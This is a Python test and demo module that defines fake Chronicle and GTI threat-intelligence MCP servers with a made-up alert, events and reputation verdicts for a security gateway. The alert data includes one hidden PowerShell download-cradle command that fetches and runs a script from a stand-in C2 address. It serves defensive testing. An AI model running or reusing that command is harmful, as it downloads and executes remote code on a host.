# Copyright 2026 Google LLC
#
# Licensed under the Apache License, Version 2.0 (the "License");
# you may not use this file except in compliance with the License.
# You may obtain a copy of the License at
#
#     http://www.apache.org/licenses/LICENSE-2.0
#
# Unless required by applicable law or agreed to in writing, software
# distributed under the License is distributed on an "AS IS" BASIS,
# WITHOUT WARRANTIES OR CONDITIONS OF ANY KIND, either express or implied.
# See the License for the specific language governing permissions and
# limitations under the License.
"""Synthetic Chronicle and GTI servers for --demo runs and tests.

Every value here is made up. IP addresses come from private ranges and the
documentation ranges of RFC 5737, so the demo needs no credentials and
touches no real tenant.
"""

import contextlib

from mcp.server.fastmcp import FastMCP
from mcp.server.fastmcp.exceptions import ToolError
from mcp.shared.memory import create_connected_server_and_client_session

from .gateway import CHRONICLE, GTI, Config, Upstream

ALERT_ID = "de_demo_0001"
CONFIG = Config(
    project_id="demo-project-316",
    customer_id="demo-customer-316",
    region="us",
    vt_apikey="",
    gti_command=[],
)
PAYLOAD_SHA256 = "5f3a" + "0" * 56 + "c0de"
C2_IP = "203.0.113.45"
CDN_IP = "198.51.100.23"
HOST_IP = "10.20.4.15"
FILE_SERVER_IP = "10.20.7.8"

ALERT = {
    "id": ALERT_ID,
    "displayName": "Suspicious PowerShell Download Cradle",
    "severity": "HIGH",
    "detectionTime": "2026-01-15T10:32:00Z",
    "principal": {
        "hostname": "SRV-APP-04",
        "ip": [HOST_IP],
        "user": {"userid": "CORP\\avasquez", "user_display_name": "Alex Vasquez"},
        "process": {
            "command_line": (
                "powershell.exe -nop -w hidden -c IEX (New-Object Net.WebClient)"
                f".DownloadString('http://{C2_IP}/payload.ps1')"
            )
        },
    },
    "target": {"ip": [C2_IP], "url": f"http://{C2_IP}/payload.ps1"},
}

EVENTS = [
    {
        "metadata": {
            "event_type": "PROCESS_LAUNCH",
            "event_timestamp": "2026-01-15T10:31:58Z",
        },
        "principal": {
            "hostname": "SRV-APP-04",
            "process": {"command_line": "cmd.exe /c powershell.exe"},
        },
        "target": {
            "process": {"command_line": ALERT["principal"]["process"]["command_line"]}
        },
    },
    {
        "metadata": {
            "event_type": "NETWORK_CONNECTION",
            "event_timestamp": "2026-01-15T10:32:01Z",
        },
        "principal": {"hostname": "SRV-APP-04", "ip": [HOST_IP]},
        "target": {"ip": [C2_IP], "port": 80},
    },
    {
        "metadata": {
            "event_type": "FILE_CREATION",
            "event_timestamp": "2026-01-15T10:32:04Z",
        },
        "principal": {"hostname": "SRV-APP-04"},
        "target": {
            "file": {
                "full_path": "C:\\Users\\avasquez\\AppData\\Local\\Temp\\svchelper.exe",
                "sha256": PAYLOAD_SHA256,
            }
        },
    },
    {
        "metadata": {
            "event_type": "NETWORK_CONNECTION",
            "event_timestamp": "2026-01-15T10:33:10Z",
        },
        "principal": {"hostname": "SRV-APP-04", "ip": [HOST_IP]},
        "target": {"ip": [CDN_IP], "port": 443},
    },
    {
        "metadata": {
            "event_type": "USER_LOGIN",
            "event_timestamp": "2026-01-15T10:41:22Z",
        },
        "principal": {"hostname": "SRV-APP-04", "ip": [HOST_IP]},
        "target": {
            "hostname": "FS-02",
            "ip": [FILE_SERVER_IP],
            "user": {"userid": "CORP\\avasquez"},
        },
        "extensions": {"auth": {"mechanism": "NETWORK"}},
    },
]


def chronicle_server() -> FastMCP:
    server = FastMCP("demo-chronicle")

    @server.tool()
    def get_security_alert(
        project_id: str, customer_id: str, region: str, alert_id: str
    ) -> dict:
        """Get a Chronicle alert by ID."""
        if alert_id != ALERT_ID:
            raise ToolError(f"NOT_FOUND: alert {alert_id} does not exist")
        return {
            **ALERT,
            "name": f"projects/{project_id}/locations/{region}/instances/{customer_id}/alerts/{alert_id}",
        }

    @server.tool()
    def udm_search(project_id: str, customer_id: str, region: str, query: str) -> dict:
        """Search UDM events with a UDM query."""
        types = {event["metadata"]["event_type"] for event in EVENTS}
        wanted = {name for name in types if name in query}
        return {
            "events": [
                event
                for event in EVENTS
                if not wanted or event["metadata"]["event_type"] in wanted
            ]
        }

    @server.tool()
    def summarize_entity(
        project_id: str, customer_id: str, region: str, value: str
    ) -> dict:
        """Summarize what Chronicle knows about an entity."""
        if "avasquez" not in value.lower():
            return {}
        return {
            "entity": {"user": {"userid": "CORP\\avasquez"}},
            "first_seen": "2024-03-02T08:00:00Z",
            "groups": ["Domain Admins", "IT Operations"],
            "alert_count_30d": 3,
        }

    @server.tool()
    def list_security_alerts(project_id: str, customer_id: str, region: str) -> dict:
        """List recent Chronicle alerts."""
        return {
            "alerts": [
                {
                    "id": ALERT_ID,
                    "displayName": ALERT["displayName"],
                    "hostname": "SRV-APP-04",
                },
                {
                    "id": "de_demo_0002",
                    "displayName": "SMB Logon From Server",
                    "hostname": "FS-02",
                },
            ]
        }

    @server.tool()
    def get_ioc_match(project_id: str, customer_id: str, region: str) -> dict:
        """List IOC matches."""
        return {
            "matches": [{"artifact": {"ip": C2_IP}, "sources": ["Demo Intel Feed"]}]
        }

    @server.tool()
    def create_rule(
        project_id: str, customer_id: str, region: str, rule_text: str
    ) -> dict:
        """A write tool that the gateway must never expose."""
        raise ToolError("create_rule must not be reachable")

    return server


def gti_server() -> FastMCP:
    server = FastMCP("demo-gti")

    @server.tool()
    def get_ip_address_report(ip_address: str) -> dict:
        """Get a GTI report for an IP address."""
        verdicts = {C2_IP: ("malicious", 14), CDN_IP: ("harmless", 0)}
        if ip_address not in verdicts:
            return {"error": "VirusTotal API Error: NotFoundError - Resource not found"}
        verdict, malicious = verdicts[ip_address]
        return {
            "id": ip_address,
            "attributes": {
                "verdict": verdict,
                "last_analysis_stats": {"malicious": malicious},
            },
        }

    @server.tool()
    def get_file_report(hash: str) -> dict:
        """Get a GTI report for a file hash."""
        if hash.lower() != PAYLOAD_SHA256:
            return {"error": "VirusTotal API Error: NotFoundError - Resource not found"}
        return {
            "id": hash,
            "attributes": {
                "verdict": "malicious",
                "popular_threat_label": "trojan.powershell/downloader",
            },
        }

    @server.tool()
    def get_domain_report(domain: str) -> dict:
        """Get a GTI report for a domain."""
        return {"error": "VirusTotal API Error: NotFoundError - Resource not found"}

    @server.tool()
    def get_url_report(url: str) -> dict:
        """Get a GTI report for a URL."""
        return {"error": "VirusTotal API Error: NotFoundError - Resource not found"}

    @server.tool()
    def analyse_file(file_path: str) -> dict:
        """An upload tool that the gateway must never expose."""
        raise ToolError("analyse_file must not be reachable")

    return server


async def connect(
    stack: contextlib.AsyncExitStack, use_gti: bool = True
) -> list[Upstream]:
    """Connect the gateway to the synthetic servers, in this process."""
    chronicle = await stack.enter_async_context(
        create_connected_server_and_client_session(chronicle_server())
    )
    tenant = {
        "project_id": CONFIG.project_id,
        "customer_id": CONFIG.customer_id,
        "region": CONFIG.region,
    }
    upstreams = [Upstream(CHRONICLE, chronicle, tenant=tenant)]
    if use_gti:
        gti = await stack.enter_async_context(
            create_connected_server_and_client_session(gti_server())
        )
        upstreams.append(Upstream(GTI, gti, concurrency=2))
    return upstreams
